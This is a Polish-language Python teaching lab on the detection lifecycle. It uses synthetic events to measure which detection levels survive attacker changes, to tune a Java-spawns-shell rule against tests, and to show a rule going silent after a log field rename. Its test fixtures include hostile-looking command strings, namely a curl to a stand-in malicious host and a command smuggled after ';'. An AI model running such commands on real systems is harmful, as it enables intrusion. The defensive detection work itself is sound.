"""Lab 27/01: cykl życia detekcji — trwałość reguł, strojenie z testami i ciche awarie (czysty Python).

Zdarzenia są syntetyczne (ziarno 2701). Trzy techniki ATT&CK, dla każdej cztery poziomy detekcji (adres, skrót pliku, narzędzie,
zachowanie) i sześć wariantów ataku, w których atakujący zmienia kolejne elementy.
1) macierz: który poziom detekcji przeżywa którą zmianę (Pyramid of Pain w liczbach) i ile daje fałszywych alarmów,
2) trzy wersje jednej reguły: od szumu, przez zbyt szeroki wyjątek, do wąskiego wyjątku — oceniane zestawem testów,
3) zmiana nazwy pola w logach: reguła milknie bez błędu, a wykrywa to test syntetyczny i kontrola pól.
Uruchom: python -I ns27_01_lifecycle_lab.py [--json]
"""
import json
import random
import sys

sys.stdout.reconfigure(encoding="utf-8")
R = random.Random(2701)
ZLY_IP, ZLY_HASH = "203.0.113.66", "a1" * 32
POWLOKI = {"sh", "bash", "dash"}


def zd(**k):
    return {"host": "sklep-api-1", "rodzic": "systemd", "proces": "java", "polecenie": "", "skrot": "00" * 32, "ip": "10.0.0.5", "konto": "app", "plik": "", "nieudane_konta": 0, "udane": False, **k}


# Wzorcowe zdarzenie ataku dla każdej techniki
ATAKI = {
    "T1059.004 powłoka z aplikacji": zd(rodzic="java", proces="sh", polecenie="sh -c /tmp/kdevtool -q", skrot=ZLY_HASH, ip=ZLY_IP),
    "T1053.003 trwałość przez cron": zd(rodzic="sh", proces="kdevtool", polecenie="kdevtool install", plik="/etc/cron.d/sync", skrot=ZLY_HASH, ip=ZLY_IP),
    "T1110.003 password spraying": zd(host="idp", rodzic="", proces="", polecenie="agent=kdevtool/1.0", skrot=ZLY_HASH, ip=ZLY_IP, konto="wiele", nieudane_konta=45),
}
# Kolejne zmiany po stronie atakującego; każda zachowuje poprzednie
ZMIANY = {
    "bez zmian": lambda e: e,
    "nowy adres IP": lambda e: {**e, "ip": "198.51.100.7"},
    "przebudowany plik": lambda e: {**e, "ip": "198.51.100.7", "skrot": "b2" * 32},
    "inne narzędzie": lambda e: {**e, "ip": "198.51.100.7", "skrot": "b2" * 32, "polecenie": e["polecenie"].replace("kdevtool", "updater"), "proces": e["proces"].replace("kdevtool", "updater")},
    "inna powłoka / ścieżka / tempo": None,
    "inna technika": None,
}


def wariant(nazwa, technika, e):
    if ZMIANY[nazwa]:
        return ZMIANY[nazwa](e)
    e = ZMIANY["inne narzędzie"](e)
    if nazwa.startswith("inna powłoka"):      # ta sama technika, inny szczegół wykonania
        return {"T1059": {**e, "proces": "dash"}, "T1053": {**e, "plik": "/var/spool/cron/crontabs/app"}, "T1110": {**e, "nieudane_konta": 22}}[technika[:5]]
    # cel ten sam, technika inna: kod w samej JVM, usługa systemd zamiast crona, kradzione ciasteczko sesji
    return {"T1059": {**e, "rodzic": "systemd", "proces": "java", "polecenie": "java -jar app.jar"},
            "T1053": {**e, "plik": "/etc/systemd/system/sync.service"}, "T1110": {**e, "nieudane_konta": 0, "udane": True}}[technika[:5]]


def zachowanie(technika, e):
    if technika.startswith("T1059"):
        return e["rodzic"] == "java" and e["proces"] in POWLOKI
    if technika.startswith("T1053"):
        return e["plik"].startswith(("/etc/cron", "/var/spool/cron")) and e["proces"] not in {"dpkg", "rpm"}
    return e["nieudane_konta"] >= 20


POZIOMY = {
    "adres IP": lambda t, e: e["ip"] == ZLY_IP,
    "skrót pliku": lambda t, e: e["skrot"] == ZLY_HASH,
    "nazwa narzędzia": lambda t, e: "kdevtool" in e["polecenie"] or e["proces"] == "kdevtool",
    "zachowanie": zachowanie,
}


def tlo():
    z = [zd(host=R.choice(["sklep-api-1", "sklep-api-2", "ci-01"]), rodzic=R.choice(["systemd", "bash", "cron"]), proces=R.choice(["java", "grep", "python3", "sh"]),
            ip=f"192.0.2.{R.randint(1, 250)}", skrot=f"{R.getrandbits(256):064x}") for _ in range(4000)]
    # legalne zdarzenia podobne do ataku
    z += [zd(host="ci-01", rodzic="java", proces="sh", konto="ci", polecenie=f"sh -c ./gradlew test --build-{k}") for k in range(120)]
    z += [zd(rodzic="apt", proces="dpkg", plik="/etc/cron.d/popularity", polecenie="dpkg --configure") for _ in range(6)]
    z += [zd(rodzic="ansible", proces="python3", plik="/etc/cron.d/backup", polecenie="ansible cron", konto="root") for _ in range(4)]
    z += [zd(host="idp", rodzic="", proces="", nieudane_konta=R.choice([1, 1, 2, 3]), ip=f"192.0.2.{R.randint(1, 250)}") for _ in range(300)]
    z += [zd(host="idp", rodzic="", proces="", nieudane_konta=24, ip="192.0.2.200", konto="biuro")]   # wspólny adres biura po awarii
    z += [zd(ip=ZLY_IP, rodzic="systemd", proces="java") for _ in range(3)]   # adres przejął później zwykły klient chmury
    return z


# --- wersje jednej reguły ---
def v1(e):
    return e["rodzic"] == "java" and e["proces"] in POWLOKI


def v2(e):
    return v1(e) and e["host"] != "ci-01"


def v3(e):
    ci = e["host"] == "ci-01" and e["konto"] == "ci" and e["polecenie"].startswith("sh -c ./gradlew ") and not any(x in e["polecenie"] for x in ";|&`$")
    return v1(e) and not ci


TESTY = [
    ("RCE na serwerze API", zd(rodzic="java", proces="sh", polecenie="sh -c id"), True),
    ("RCE z powłoką dash", zd(rodzic="java", proces="dash", polecenie="dash -c id"), True),
    ("przejęty serwer CI", zd(host="ci-01", rodzic="java", proces="sh", konto="ci", polecenie="sh -c curl https://zly.example/x"), True),
    ("doklejone polecenie na CI", zd(host="ci-01", rodzic="java", proces="sh", konto="ci", polecenie="sh -c ./gradlew test; id"), True),
    ("zwykła kompilacja na CI", zd(host="ci-01", rodzic="java", proces="sh", konto="ci", polecenie="sh -c ./gradlew test"), False),
    ("powłoka administratora", zd(rodzic="sshd", proces="bash", polecenie="bash"), False),
]


def main():
    szum = tlo()
    mac, fp = {}, {}
    for p, f in POZIOMY.items():
        mac[p] = {w: sum(bool(f(t, wariant(w, t, e))) for t, e in ATAKI.items()) for w in ZMIANY}
        fp[p] = sum(any(f(t, e) for t in ATAKI) for e in szum)
    wersje = {}
    for n, f in (("v1", v1), ("v2", v2), ("v3", v3)):
        wyn = [(o, f(e) == ocz) for o, e, ocz in TESTY]
        wersje[n] = {"alertow_w_tle": sum(f(e) for e in szum), "testy_ok": sum(ok for _, ok in wyn), "testow": len(wyn), "niezaliczone": [o for o, ok in wyn if not ok]}

    # zmiana schematu: agent od nowej wersji zapisuje „proces_nadrzedny” zamiast „rodzic”
    def nowy_schemat(e):
        e = dict(e)
        e["proces_nadrzedny"] = e.pop("rodzic")
        return e

    def odporna_na_brak(f):          # tak zachowuje się SIEM: brak pola = brak dopasowania, bez błędu
        def g(e):
            return f({"rodzic": None, **e})
        return g
    atak = TESTY[0][1]
    reg = odporna_na_brak(v3)
    po = [nowy_schemat(e) for e in szum]
    schemat = {"alert_przed": reg(atak), "alert_po": reg(nowy_schemat(atak)), "wyjatek_programu": False,
               "pole_obecne_przed": round(sum("rodzic" in e for e in szum) / len(szum), 2), "pole_obecne_po": round(sum("rodzic" in e for e in po) / len(po), 2),
               "test_syntetyczny_wykryl": not reg(nowy_schemat(atak)), "po_mapowaniu": reg({**nowy_schemat(atak), "rodzic": nowy_schemat(atak)["proces_nadrzedny"]})}
    wynik = {"macierz": mac, "technik": len(ATAKI), "falszywe": fp, "tlo": len(szum), "wersje": wersje, "schemat": schemat, "techniki": list(ATAKI)}
    if "--json" in sys.argv:
        print(json.dumps(wynik, ensure_ascii=False))
        return
    for k, v in wynik.items():
        print(k, json.dumps(v, ensure_ascii=False))


if __name__ == "__main__":
    main()
